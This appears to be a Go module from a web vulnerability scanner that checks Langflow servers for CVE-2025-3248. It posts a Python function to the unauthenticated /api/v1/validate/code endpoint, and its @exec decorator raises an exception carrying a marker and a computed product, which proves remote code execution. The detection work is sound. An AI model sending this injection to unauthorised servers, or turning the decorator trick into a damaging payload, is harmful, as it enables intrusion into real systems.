package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strconv"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Langflow{}) }

const ruleLangflowValidate = "app.langflow.cve-2025-3248"

// Langflow checks Langflow for CVE-2025-3248 (before 1.3.0):
// /api/v1/validate/code, which needs no credentials, compiles the posted
// function definitions and runs them, and Python runs a definition's
// decorators and default arguments as it defines it: anyone runs code on
// the server. Exploited widely (CISA KEV).
//
// It reads /api/v1/version (Langflow and its version); where that doesn't
// rule it out, it posts a function whose decorator raises an exception
// holding a random marker and a product: the marker and product in the
// errors returned mean the decorator ran. It runs nothing else.
// Validated on 1.2.0 and 1.3.0 in test/labs/langflow.
type Langflow struct{}

func (Langflow) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.langflow",
		Name: "Langflow code validation runs code (CVE-2025-3248)",
		Description: "On Langflow (its version endpoint), posts /api/v1/validate/code a function whose decorator raises " +
			"an exception holding a marker and a product: both in the errors returned mean posted code runs. Nothing " +
			"else runs.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "langflow", "python", "ai", "rce"},
		Rules:         []string{ruleLangflowValidate},
	}
}

func (Langflow) Run(ctx context.Context, env *engine.Env) error {
	vx, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/api/v1/version"}).String())
	if err != nil || vx.Response.StatusCode != http.StatusOK {
		return nil
	}
	var v struct {
		Version string `json:"version"`
		Package string `json:"package"`
	}
	if json.Unmarshal(vx.Body, &v) != nil || v.Package != "Langflow" {
		return nil
	}
	if pv, ok := versions.ParseVersion(v.Version); ok {
		fixed, _ := versions.ParseVersion("1.3.0")
		if versions.Compare(pv, fixed) >= 0 {
			env.Note("Langflow " + v.Version + " is 1.3.0 or later: CVE-2025-3248 not tried")
			return nil
		}
	}
	m := make([]byte, 6)
	_, _ = rand.Read(m)
	marker := "yawast" + hex.EncodeToString(m) + "-"
	a, b := airflowFactor(), airflowFactor()
	code := fmt.Sprintf("@exec(\"raise Exception('%s'+str(%d*%d))\")\ndef yawast():\n  pass\n", marker, a, b)
	body, _ := json.Marshal(map[string]string{"code": code})
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/api/v1/validate/code"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	ex, err := env.HTTP.Do(req)
	want := marker + strconv.FormatInt(a*b, 10)
	if err != nil || !bytes.Contains(ex.Body, []byte(want)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = code
	ev.Highlight = want
	ev.Data = map[string]string{"version": v.Version,
		"shown": "the function's decorator ran as it was defined: the errors returned held the exception it raised, " +
			"with the product it computed"}
	env.Emit(finding.Finding{RuleID: ruleLangflowValidate, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "code", ParameterIn: "body"},
		Evidence: ev})
	return nil
}
